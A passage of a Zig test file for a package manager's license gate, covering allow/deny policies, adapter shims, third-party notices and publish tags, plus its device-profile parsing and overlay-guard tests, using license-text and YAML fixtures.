        .sub_path = "pkgs/mit_pkg/LICENSE",
        .data = "MIT License\nCopyright (c) 2026 MIT Upstream\nPermission is hereby granted, free of charge, without restriction.\n",
    });

    const store = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store);

    const app_yaml = try std.fmt.allocPrint(
        alloc,
        "package:\n  name: notice-app\n  version: 0.5.0\n  license: MIT\n" ++
            "licenses:\n  allow: [MIT, Apache-2.0, BSD-2-Clause, BSD-3-Clause]\n  deny: [GPL-2.0, GPL-3.0, AGPL-3.0]\n" ++
            "libs:\n" ++
            "  mit_pkg:\n    source: path\n    path: {s}/pkgs/mit_pkg\n" ++
            "  apache_pkg:\n    source: path\n    path: {s}/pkgs/apache_pkg\n",
        .{ root, root },
    );
    defer alloc.free(app_yaml);
    var m = try manifest.Manifest.parseFromYaml(alloc, app_yaml);
    defer m.deinit();

    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    const n = try fetcher.installManifestDeps(alloc, std.testing.io, &m, &lf, &.{}, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
        .store_root = store,
        .run_builds = false,
    });
    try std.testing.expectEqual(@as(usize, 2), n);
    try std.testing.expect(lf.sections.items[0].findEntry("apache_pkg") != null);
    try std.testing.expect(lf.sections.items[0].findEntry("mit_pkg") != null);

    // Deterministic `THIRD_PARTY_NOTICES.md` generation (identical across repeated runs, preserves copyright + NOTICE + LICENSE).
    var opened_st = try store_mod.Store.openRoot(alloc, store);
    defer opened_st.deinit(alloc);
    const notices1 = try lf.sections.items[0].generateNotices(alloc, std.testing.io, &opened_st.ok, m.name, m.version);
    defer alloc.free(notices1);
    const notices2 = try lf.sections.items[0].generateNotices(alloc, std.testing.io, &opened_st.ok, m.name, m.version);
    defer alloc.free(notices2);
    try std.testing.expectEqualStrings(notices1, notices2);
    try std.testing.expect(std.mem.indexOf(u8, notices1, "# Third-Party Software Notices") != null);
    try std.testing.expect(std.mem.indexOf(u8, notices1, "- SPDX License: `Apache-2.0`") != null);
    try std.testing.expect(std.mem.indexOf(u8, notices1, "- SPDX License: `MIT`") != null);
    try std.testing.expect(std.mem.indexOf(u8, notices1, "Copyright 2026 Apache Upstream") != null);
    try std.testing.expect(std.mem.indexOf(u8, notices1, "Copyright (c) 2026 MIT Upstream") != null);
    try std.testing.expect(std.mem.indexOf(u8, notices1, "### NOTICE") != null);
    try std.testing.expect(std.mem.indexOf(u8, notices1, "### LICENSE") != null);

    // Publish monorepo-subdir, explicit tag_prefix, and repo-root tag formatting (#1549).
    const sub_tag = try semver.formatPublishTagAlloc(alloc, "quickmetal", null, "0.2.5", true);
    defer alloc.free(sub_tag);
    try std.testing.expectEqualStrings("quickmetal-v0.2.5", sub_tag);
    const prefixed_tag = try semver.formatPublishTagAlloc(alloc, "quickpack", "qpk", "0.7.0", true);
    defer alloc.free(prefixed_tag);
    try std.testing.expectEqualStrings("qpk-v0.7.0", prefixed_tag);
    const root_tag = try semver.formatPublishTagAlloc(alloc, "quicksilver", null, "0.2.5", false);
    defer alloc.free(root_tag);
    try std.testing.expectEqualStrings("v0.2.5", root_tag);

    // Publish license gate refuses fail-closed on GPL dep!
    try tmp.dir.createDirPath(std.testing.io, "pkgs/gpl_bad");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/gpl_bad/COPYING",
        .data = "GNU GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n",
    });
    const bad_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/gpl_bad", .{root});
    defer alloc.free(bad_dir);
    var bad_h = try store_mod.Dir.openPath(alloc, bad_dir);
    defer bad_h.close();
    var bad_rep = try license.checkPackageTree(alloc, &bad_h, &m.license_policy.?, .{ .package_name = "gpl_bad" });
    defer bad_rep.deinit();
    try std.testing.expect(bad_rep.blocked);
}

test "quickpack.license: post-adapter tree check (shim + synthesized manifest), lock license, and adapted notices" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 1. Clean CMake upstream with no license metadata of its own: only the copied shim
    //    carries an Apache-2.0 header post-adapter.
    try tmp.dir.createDirPath(std.testing.io, "pkgs/adapted_apache");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/adapted_apache/CMakeLists.txt",
        .data = "project(adapted_apache VERSION 1.0.0)\nadd_library(adapted_apache SHARED a.cpp)\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkgs/adapted_apache/a.cpp", .data = "int adapted_apache_entry() { return 0; }\n" });
    try tmp.dir.createDirPath(std.testing.io, "shims");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "shims/apache_shim.c",
        .data = "// " ++ license.MARKER_ASCII ++ " Apache-2.0\nint qs_shim_apache(void) { return 0; }\n",
    });

    // 2. Clean MIT CMake upstream paired with a shim carrying a denied GPL SPDX header.
    try tmp.dir.createDirPath(std.testing.io, "pkgs/shim_gpl");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/shim_gpl/LICENSE",
        .data = "MIT License\nCopyright (c) 2026 Shim GPL Author\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/shim_gpl/CMakeLists.txt",
        .data = "project(shim_gpl VERSION 1.0.0)\nadd_library(shim_gpl SHARED a.cpp)\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkgs/shim_gpl/a.cpp", .data = "int shim_gpl_entry() { return 0; }\n" });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "shims/gpl_shim.c",
        .data = "// " ++ license.MARKER_ASCII ++ " GPL-3.0-only\nint qs_shim_gpl(void) { return 0; }\n",
    });

    // 3. Upstream with no license metadata at all -> synthesized `.quickpack-adapted.yaml` cannot
    //    supply one; post-adapter check fails closed on the missing SPDX.
    try tmp.dir.createDirPath(std.testing.io, "pkgs/adapted_missing");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/adapted_missing/CMakeLists.txt",
        .data = "project(adapted_missing VERSION 1.0.0)\nadd_library(adapted_missing SHARED a.cpp)\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkgs/adapted_missing/a.cpp", .data = "int adapted_missing_entry() { return 0; }\n" });

    // 4. Native Cargo crate declaring a denied license; the synthesized `.quickpack-adapted.yaml`
    //    copies `package.license: GPL-3.0` and the post-adapter check reads it.
    try tmp.dir.createDirPath(std.testing.io, "pkgs/cargo_gpl/src");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/cargo_gpl/Cargo.toml",
        .data = "[package]\nname = \"cargo_gpl\"\nversion = \"0.1.0\"\nlicense = \"GPL-3.0\"\n\n[lib]\ncrate-type = [\"cdylib\"]\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkgs/cargo_gpl/src/lib.rs", .data = "pub fn noop() {}\n" });

    const app_yaml = try std.fmt.allocPrint(
        alloc,
        "package:\n  name: adapted-license-app\n  version: 0.1.0\n" ++
            "libs:\n" ++
            "  adapted_apache:\n    source: path\n    path: {s}/pkgs/adapted_apache\n" ++
            "    adapter:\n      kind: overlay\n      language: c\n      shim: {s}/shims/apache_shim.c\n" ++
            "  shim_gpl:\n    source: path\n    path: {s}/pkgs/shim_gpl\n" ++
            "    adapter:\n      kind: overlay\n      language: c\n      shim: {s}/shims/gpl_shim.c\n" ++
            "  adapted_missing:\n    source: path\n    path: {s}/pkgs/adapted_missing\n" ++
            "  cargo_gpl:\n    source: path\n    path: {s}/pkgs/cargo_gpl\n",
        .{ root, root, root, root, root, root },
    );
    defer alloc.free(app_yaml);
    var m = try manifest.Manifest.parseFromYaml(alloc, app_yaml);
    defer m.deinit();

    const store = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store);

    // Install succeeds without running the license gate (D1); the post-adapter gate blocks
    // shim-introduced GPL, missing license, and Cargo GPL on the installed slots!
    for ([_][]const u8{ "shim_gpl", "adapted_missing", "cargo_gpl" }) |pname| {
        var le = try fetcher.installDepWithOptions(alloc, std.testing.io, m.findDepConst(pname).?, "metal", .{
            .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
            .store_root = store,
            .run_builds = false,
        });
        defer le.deinit(alloc);

        const slot_path = try std.fmt.allocPrint(alloc, "{s}/libs/{s}", .{ store, pname });
        defer alloc.free(slot_path);
        var slot_h = try store_mod.Dir.openPath(alloc, slot_path);
        defer slot_h.close();
        var rep = try license.checkPackageTree(alloc, &slot_h, null, .{ .package_name = pname, .is_dependency = true });
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
    }

    // A synthesized `.quickpack-adapted.yaml` that declares a denied `package.license` is
    // read by the license gate even when the upstream LICENSE is permissive.
    try tmp.dir.createDirPath(std.testing.io, "pkgs/adapted_manifest_gpl");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/adapted_manifest_gpl/LICENSE",
        .data = "MIT License\nCopyright (c) 2026 Manifest GPL Author\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/adapted_manifest_gpl/.quickpack-adapted.yaml",
        .data = "package:\n  name: adapted_manifest_gpl\n  version: 1.0.0\n  license: GPL-3.0\n",
    });
    const manifest_gpl_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/adapted_manifest_gpl", .{root});
    defer alloc.free(manifest_gpl_dir);
    {
        var mh = try store_mod.Dir.openPath(alloc, manifest_gpl_dir);
        defer mh.close();
        var rep = try license.checkPackageTree(alloc, &mh, null, .{ .package_name = "adapted_manifest_gpl" });
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
    }

    // Adapter-provided shim SPDX licenses the package for the gate; Lock v4 omits `license:` (D2(a)).
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    const n = try fetcher.installManifestDeps(alloc, std.testing.io, &m, &lf, &.{"adapted_apache"}, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
        .store_root = store,
        .run_builds = false,
    });
    try std.testing.expectEqual(@as(usize, 1), n);
    const le = lf.sections.items[0].findEntry("adapted_apache").?;
    try std.testing.expectEqualStrings("overlay", le.adapter.?);
    const shim_installed = try std.fmt.allocPrint(alloc, "{s}/libs/adapted_apache/.quickpack-shim/apache_shim.c", .{store});
    defer alloc.free(shim_installed);
    _ = try std.Io.Dir.cwd().statFile(std.testing.io, shim_installed, .{});
    const lock_yaml = try lf.serialize(alloc);
    defer alloc.free(lock_yaml);
    try std.testing.expect(std.mem.indexOf(u8, lock_yaml, "license:") == null);

    // Gate passes on the installed adapted_apache slot (detects Apache-2.0 from copied shim).
    const adapted_slot = try std.fmt.allocPrint(alloc, "{s}/libs/adapted_apache", .{store});
    defer alloc.free(adapted_slot);
    {
        var sh = try store_mod.Dir.openPath(alloc, adapted_slot);
        defer sh.close();
        var rep = try license.checkPackageTree(alloc, &sh, null, .{ .package_name = "adapted_apache", .is_dependency = true });
        defer rep.deinit();
        try std.testing.expect(!rep.blocked);
        try std.testing.expectEqualStrings("Apache-2.0", rep.primary_license.?);
    }

    // `THIRD_PARTY_NOTICES.md` includes the adapted package (declaredLicense reads root files only).
    var opened_st_adapt = try store_mod.Store.openRoot(alloc, store);
    defer opened_st_adapt.deinit(alloc);
    const notices_md = try lf.sections.items[0].generateNotices(alloc, std.testing.io, &opened_st_adapt.ok, m.name, m.version);
    defer alloc.free(notices_md);
    try std.testing.expect(std.mem.indexOf(u8, notices_md, "adapted_apache") != null);
}

test "quickpack.license: dual LICENSE files, ecosystem manifests, deny/allow precedence, wildcard and allow_unknown policies, and adapt denial" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    const mit_text = "MIT License\nCopyright (c) 2026 Fixture Authors\nPermission is hereby granted, free of charge, without restriction.\n";
    const apache_text = "Apache License\nVersion 2.0, January 2004\nhttp://www.apache.org/licenses/LICENSE-2.0\n";
    const gpl_text = "GNU GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n";

    // 1. `LICENSE-MIT` + `LICENSE-APACHE` summarize as `MIT OR Apache-2.0`.
    try tmp.dir.createDirPath(std.testing.io, "pkgs/dual_lic");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkgs/dual_lic/LICENSE-MIT", .data = mit_text });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkgs/dual_lic/LICENSE-APACHE", .data = apache_text });
    const dual_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/dual_lic", .{root});
    defer alloc.free(dual_dir);
    var dual_h = try store_mod.Dir.openPath(alloc, dual_dir);
    defer dual_h.close();
    var rep_dual = try license.checkPackageLicense(alloc, std.testing.io, &dual_h, true, null);
    defer rep_dual.deinit();
    try std.testing.expect(!rep_dual.blocked);
    try std.testing.expectEqualStrings("MIT OR Apache-2.0", rep_dual.primary_license.?);
    try std.testing.expectEqual(license.LicenseCategory.permissive, rep_dual.primary_category);

    // 2. Ecosystem manifests: `Cargo.toml`, `package.json`, `pyproject.toml`.
    try tmp.dir.createDirPath(std.testing.io, "pkgs/cargo_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/cargo_pkg/Cargo.toml",
        .data = "[package]\nname = \"demo\"\nversion = \"0.1.0\"\nlicense = \"MIT OR Apache-2.0\"\n",
    });
    const cargo_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/cargo_pkg", .{root});
    defer alloc.free(cargo_dir);
    var cargo_h = try store_mod.Dir.openPath(alloc, cargo_dir);
    defer cargo_h.close();
    var rep_cargo = try license.checkPackageLicense(alloc, std.testing.io, &cargo_h, true, null);
    defer rep_cargo.deinit();
    try std.testing.expect(!rep_cargo.blocked);
    try std.testing.expectEqualStrings("MIT OR Apache-2.0", rep_cargo.primary_license.?);

    try tmp.dir.createDirPath(std.testing.io, "pkgs/npm_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/npm_pkg/package.json",
        .data = "{\"name\":\"demo\",\"license\":\"BSD-3-Clause\"}\n",
    });
    const npm_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/npm_pkg", .{root});
    defer alloc.free(npm_dir);
    var npm_h = try store_mod.Dir.openPath(alloc, npm_dir);
    defer npm_h.close();
    var rep_npm = try license.checkPackageLicense(alloc, std.testing.io, &npm_h, true, null);
    defer rep_npm.deinit();
    try std.testing.expect(!rep_npm.blocked);
    try std.testing.expectEqualStrings("BSD-3-Clause", rep_npm.primary_license.?);

    try tmp.dir.createDirPath(std.testing.io, "pkgs/py_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/py_pkg/pyproject.toml",
        .data = "[project]\nname = \"demo\"\nlicense = { text = \"ISC\" }\n",
    });
    const py_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/py_pkg", .{root});
    defer alloc.free(py_dir);
    var py_h = try store_mod.Dir.openPath(alloc, py_dir);
    defer py_h.close();
    var rep_py = try license.checkPackageLicense(alloc, std.testing.io, &py_h, true, null);
    defer rep_py.deinit();
    try std.testing.expect(!rep_py.blocked);
    try std.testing.expectEqualStrings("ISC", rep_py.primary_license.?);

    // 3. GPL and missing-license fixtures.
    try tmp.dir.createDirPath(std.testing.io, "pkgs/gpl_pkg");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkgs/gpl_pkg/COPYING", .data = gpl_text });
    const gpl_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/gpl_pkg", .{root});
    defer alloc.free(gpl_dir);
    var gpl_h = try store_mod.Dir.openPath(alloc, gpl_dir);
    defer gpl_h.close();

    try tmp.dir.createDirPath(std.testing.io, "pkgs/bare_pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkgs/bare_pkg/lib.c",
        .data = "int bare(void) { return 0; }\n",
    });
    const bare_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/bare_pkg", .{root});
    defer alloc.free(bare_dir);
    var bare_h = try store_mod.Dir.openPath(alloc, bare_dir);
    defer bare_h.close();

    // 4. `deny:` overrides `allow:`.
    try tmp.dir.createDirPath(std.testing.io, "pkgs/mit_only");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkgs/mit_only/LICENSE", .data = mit_text });
    const mit_only_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/mit_only", .{root});
    defer alloc.free(mit_only_dir);
    var mit_only_h = try store_mod.Dir.openPath(alloc, mit_only_dir);
    defer mit_only_h.close();
    var m_deny = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: deny-app
        \\  version: 0.1.0
        \\licenses:
        \\  allow: [MIT, GPL-3.0]
        \\  deny: [GPL-3.0]
        \\
    );
    defer m_deny.deinit();
    var rep_deny = try license.checkPackageLicense(alloc, std.testing.io, &gpl_h, true, &m_deny.license_policy.?);
    defer rep_deny.deinit();
    try std.testing.expect(rep_deny.blocked);
    try std.testing.expect(std.mem.indexOf(u8, rep_deny.block_reason.?, "deny") != null);
    var rep_deny_mit = try license.checkPackageLicense(alloc, std.testing.io, &mit_only_h, true, &m_deny.license_policy.?);
    defer rep_deny_mit.deinit();
    try std.testing.expect(!rep_deny_mit.blocked);

    // 5. `allow: ["*"]` permits copyleft and missing licenses.
    var m_wild = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: wildcard-app
        \\  version: 0.1.0
        \\licenses:
        \\  allow: ["*"]
        \\
    );
    defer m_wild.deinit();
    try std.testing.expect(m_wild.license_policy.?.allowsWildcard());
    try std.testing.expectEqual(@as(usize, 1), m_wild.license_policy.?.allow.items.len);
    var rep_wild_gpl = try license.checkPackageLicense(alloc, std.testing.io, &gpl_h, true, &m_wild.license_policy.?);
    defer rep_wild_gpl.deinit();
    try std.testing.expect(!rep_wild_gpl.blocked);
    var rep_wild_bare = try license.checkPackageLicense(alloc, std.testing.io, &bare_h, true, &m_wild.license_policy.?);
    defer rep_wild_bare.deinit();
    try std.testing.expect(!rep_wild_bare.blocked);

    // 6. `allow_unknown: true` permits missing license metadata but still blocks strong copyleft.
    var m_unknown = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: unknown-app
        \\  version: 0.1.0
        \\licenses:
        \\  allow_unknown: true
        \\
    );
    defer m_unknown.deinit();
    var rep_unknown_bare = try license.checkPackageLicense(alloc, std.testing.io, &bare_h, true, &m_unknown.license_policy.?);
    defer rep_unknown_bare.deinit();
    try std.testing.expect(!rep_unknown_bare.blocked);
    var rep_unknown_gpl = try license.checkPackageLicense(alloc, std.testing.io, &gpl_h, true, &m_unknown.license_policy.?);
    defer rep_unknown_gpl.deinit();
    try std.testing.expect(rep_unknown_gpl.blocked);

    // 7. `license_policy:` root alias parses into the same policy struct and applies it at check time:
    // MIT is permitted by default, so denying MIT through the alias can only block if the alias was parsed.
    var m_alias = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: alias-app
        \\  version: 0.1.0
        \\license_policy:
        \\  deny: [MIT]
        \\
    );
    defer m_alias.deinit();
    try std.testing.expect(m_alias.license_policy != null);
    try std.testing.expect(m_alias.license_policy.?.isExplicitlyDenied("MIT"));
    var rep_alias_ok = try license.checkPackageLicense(alloc, std.testing.io, &mit_only_h, true, null);
    defer rep_alias_ok.deinit();
    try std.testing.expect(!rep_alias_ok.blocked);
    var rep_alias = try license.checkPackageLicense(alloc, std.testing.io, &mit_only_h, true, &m_alias.license_policy.?);
    defer rep_alias.deinit();
    try std.testing.expect(rep_alias.blocked);

    // 8. Policy denial on a permissive tree under `deny: [MIT]`, and `declaredLicense` label read.
    try tmp.dir.createDirPath(std.testing.io, "pkgs/adaptable");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkgs/adaptable/LICENSE", .data = mit_text });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkgs/adaptable/lib.c", .data = "int upstream(void) { return 0; }\n" });
    const adapt_dir = try std.fmt.allocPrint(alloc, "{s}/pkgs/adaptable", .{root});
    defer alloc.free(adapt_dir);
    var m_adapt = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: adapt-app
        \\  version: 0.1.0
        \\licenses:
        \\  deny: [MIT]
        \\
    );
    defer m_adapt.deinit();
    var adapt_h = try store_mod.Dir.openPath(alloc, adapt_dir);
    defer adapt_h.close();
    {
        var rep_blocked = try license.checkPackageTree(alloc, &adapt_h, &m_adapt.license_policy.?, .{ .package_name = "adaptable" });
        defer rep_blocked.deinit();
        try std.testing.expect(rep_blocked.blocked);
    }
    var decl_adapt = try license.declaredLicense(alloc, &adapt_h);
    defer decl_adapt.deinit();
    try std.testing.expectEqualStrings("MIT", decl_adapt.primary.?);
}

test "quickpack.device: quickdevice.yaml capability schema, attested features, and capabilities key refusal" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 1. Full device capability profile loaded via `--device <path/to/device.yaml>` (`quickdevice.yaml` is reserved for project overlays, #366).
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "device.yaml",
        .data =
        \\device_id: apple-m5-ultra-80c-512gb
        \\chip: "Apple M5 Ultra"
        \\vendor: apple
        \\arch: arm64
        \\os: macos
        \\endpoints: [metal, metal4]
        \\gpu_family: apple10
        \\vram_gb: 512
        \\gpu_cores: 80
        \\unified_memory: true
        \\features: [nax_int8, nax_bf16, metal4]
        \\tags: [qualification-host, m5-ultra]
        \\
        ,
    });
    const qd_path = try std.fmt.allocPrint(alloc, "{s}/device.yaml", .{root});
    defer alloc.free(qd_path);

    var probe = try recipe.detectHostProbeWithIoAlloc(alloc, std.testing.io, null, qd_path, .{});
    defer probe.deinit(alloc);
    try std.testing.expectEqualStrings("metal", probe.endpoint);
    try std.testing.expectEqualStrings("apple-m5-ultra-80c-512gb", probe.device_id.?);
    try std.testing.expectEqualStrings("Apple M5 Ultra", probe.chip.?);
    try std.testing.expectEqualStrings("apple", probe.vendor.?);
    try std.testing.expectEqualStrings("apple10", probe.gpu_family.?);
    try std.testing.expectEqual(@as(?u64, 512), probe.memory_gib);
    try std.testing.expectEqual(@as(?u64, 80), probe.gpu_cores);
    try std.testing.expectEqual(@as(?bool, true), probe.unified_memory);

    // 2. Host-independent attested-feature check (#826): inject both synthetic NAX and non-NAX hosts.
    {
        const qd = @import("quickdevice");
        const yaml_text = try std.Io.Dir.cwd().readFileAlloc(std.testing.io, qd_path, alloc, .limited(64 * 1024));
        defer alloc.free(yaml_text);
        var dp = try qd.parseCompleteProfile(alloc, yaml_text, null);
        defer dp.deinit(alloc);

        var m5_info: qd.probe.QdObservation = .{
            .registry_id = 0x100000800,
            .recommended_working_set_size = 512 * 1024 * 1024 * 1024,
            .has_unified_memory = 1,
            .supports_apple10 = 1,
            .supports_metal3 = 1,
            .os_at_least_macos_15 = 1,
            .os_at_least_macos_26 = 1,
            .os_at_least_macos_26_2 = 1,
        };
        m5_info.setName("Apple M5 Ultra");
        m5_info.setArchName("applegpu_g17d");
        var nax_host = try qd.probe.buildMacOsHostProbe(alloc, "Apple M5 Ultra", 32, 512 * 1024 * 1024 * 1024, "26.2", .arm64, &.{m5_info});
        defer nax_host.deinit(alloc);

        var res_nax = try qd.resolveDevice(alloc, std.testing.io, .{
            .declared_profile = &dp,
            .provided = &.{ "metal", "cpu" },
            .synthetic_host = &nax_host,
        }, null);
        defer res_nax.deinit(alloc);
        var probe_nax = try recipe.probeFromResolution(alloc, &res_nax, qd_path);
        defer probe_nax.deinit(alloc);
        const nax_target: devmatch.Target = .{ .features = &.{"nax_int8"} };
        const nax_mp = devmatch.MatchProfile.fromDeviceProfile(&probe_nax.device_profile);
        try std.testing.expect(devmatch.accepts(&nax_mp, &nax_target).matched);

        var m4_info: qd.probe.QdObservation = .{
            .registry_id = 0x100000100,
            .recommended_working_set_size = 32 * 1024 * 1024 * 1024,
            .has_unified_memory = 1,
            .supports_apple9 = 1,
            .supports_metal3 = 1,
            .os_at_least_macos_15 = 1,
        };
        m4_info.setName("Apple M4");
        m4_info.setArchName("applegpu_g16g");
        var non_nax_host = try qd.probe.buildMacOsHostProbe(alloc, "Apple M4", 10, 32 * 1024 * 1024 * 1024, "15.4", .arm64, &.{m4_info});
        defer non_nax_host.deinit(alloc);

        var res_non_nax = try qd.resolveDevice(alloc, std.testing.io, .{
            .declared_profile = &dp,
            .provided = &.{ "metal", "cpu" },
            .synthetic_host = &non_nax_host,
        }, null);
        defer res_non_nax.deinit(alloc);
        var probe_non_nax = try recipe.probeFromResolution(alloc, &res_non_nax, qd_path);
        defer probe_non_nax.deinit(alloc);
        const non_nax_mp = devmatch.MatchProfile.fromDeviceProfile(&probe_non_nax.device_profile);
        try std.testing.expect(!devmatch.accepts(&non_nax_mp, &nax_target).matched);
    }

    // 3. M13-M21 parity: a `capabilities:` key is refused in qpk profiles just like quickdevice.
    try std.testing.expectError(error.InvalidDeviceProfile, recipe.parseDeviceProfileYaml(alloc,
        \\schema_version: 1
        \\vendor: apple
        \\endpoints: [metal]
        \\capabilities: [nax_int8]
        \\
    , &probe, true));
    try std.testing.expectError(error.InvalidDeviceProfile, recipe.parseDeviceProfileYaml(alloc,
        \\schema_version: 1
        \\vendor: apple
        \\endpoints: [metal]
        \\capabilities:
        \\  nax_int8: true
        \\
    , &probe, true));
}

test "VL-E1 R21 + #366/#826 S1c/S1d: elevating ./quickdevice.yaml refused, narrowing overlay applies with note, --device quickdevice.yaml refused, and quickterm picker" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "quickdevice.yaml",
        .data =
        \\schema_version: 1
        \\device_id: apple-m3-pro
        \\vendor: apple
        \\arch: arm64
        \\os: macos
        \\gpu_family: apple9
        \\endpoints: [metal, cpu]
        \\features: [bf16, fp16, simdgroup_matrix]
        \\add_features: [nax]
        \\
        ,
    });

    const orig_cwd = try std.process.currentPathAlloc(std.testing.io, alloc);
    defer alloc.free(orig_cwd);
    const root_z = try alloc.dupeSentinel(u8, root, 0);
    defer alloc.free(root_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(root_z.ptr));
    defer _ = std.c.chdir(orig_cwd.ptr);

    // 1. Elevating ./quickdevice.yaml is refused by quickdevice's project-overlay guard (cannot smuggle nax).
    try std.testing.expectError(error.UntrustedOverlayElevation, recipe.detectHostProbeWithIoAlloc(alloc, std.testing.io, null, null, .{}));

    // 2. Narrowing ./quickdevice.yaml succeeds and records overlay_note when it modifies the probed record.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "quickdevice.yaml",
        .data =
        \\schema_version: 1
        \\remove_features: [metal4]
        \\overrides:
        \\  QS_TEST_NOTE: "narrowed"
        \\
        ,
    });
    var probe = try recipe.detectHostProbeWithIoAlloc(alloc, std.testing.io, null, null, .{});
    defer probe.deinit(alloc);
    for (probe.features.items) |f| {
        try std.testing.expect(!std.ascii.eqlIgnoreCase(f, "metal4"));
    }
    try std.testing.expect(probe.overlay_note != null);
    try std.testing.expect(std.mem.indexOf(u8, probe.overlay_note.?, "project overlay ./quickdevice.yaml") != null);

    // 3. Passing --device quickdevice.yaml is always refused (Invariant 3 / Q01).
    try std.testing.expectError(error.InvalidDeviceProfile, recipe.detectHostProbeWithIoAlloc(alloc, std.testing.io, null, "quickdevice.yaml", .{}));

    // 4. S1d: qpk's multi-GPU backend picker delegates to quickterm (numbered sections + selection).
    {
        const qd = @import("quickdevice");
        const b0 = [_][]const u8{"cuda"};
        const b1 = [_][]const u8{ "rdna4", "hip" };
        const choices = [_]qd.DeviceChoice{
            .{ .device_id = "0000:01:00.0", .chip = "NVIDIA GeForce RTX 3090", .backends = &b0 },
            .{ .device_id = "0000:02:00.0", .chip = "AMD Radeon RX 9070 XT", .backends = &b1 },
        };
        var r = std.Io.Reader.fixed("2\n");
        var aw: std.Io.Writer.Allocating = .init(alloc);
        defer aw.deinit();
        const pick = try recipe.promptBackendChoice(alloc, &r, &aw.writer, &choices, true);
        try std.testing.expectEqualStrings("0000:02:00.0", pick.device_id);
        try std.testing.expectEqualStrings("rdna4", pick.backend);
        try std.testing.expect(std.mem.indexOf(u8, aw.written(), "[1] cuda (default)") != null);
        try std.testing.expect(std.mem.indexOf(u8, aw.written(), "[2] rdna4") != null);

        // 5. #955 B2: two GPUs sharing one backend ("cuda") — picking the second GPU must
        //    resolve THIS run to the second GPU both when HOME is unset (with a save warning)
        //    and when HOME is set (persisting for subsequent non-TTY runs).
        const ep_cuda = [_][]const u8{"cuda"};
        const prov_cuda = [_][]const u8{"cuda"};
        var g0 = qd.DeviceProfile{
            .device_id = "0000:01:00.0",
            .chip = "NVIDIA GeForce RTX 3090",
            .vendor = .nvidia,
            .gpu_family = "sm86",
            .endpoints = &ep_cuda,
        };
        g0.provenance.device_id = .host;
        g0.provenance.chip = .host;
        g0.provenance.vendor = .host;
        g0.provenance.gpu_family = .host;
        var g1 = qd.DeviceProfile{
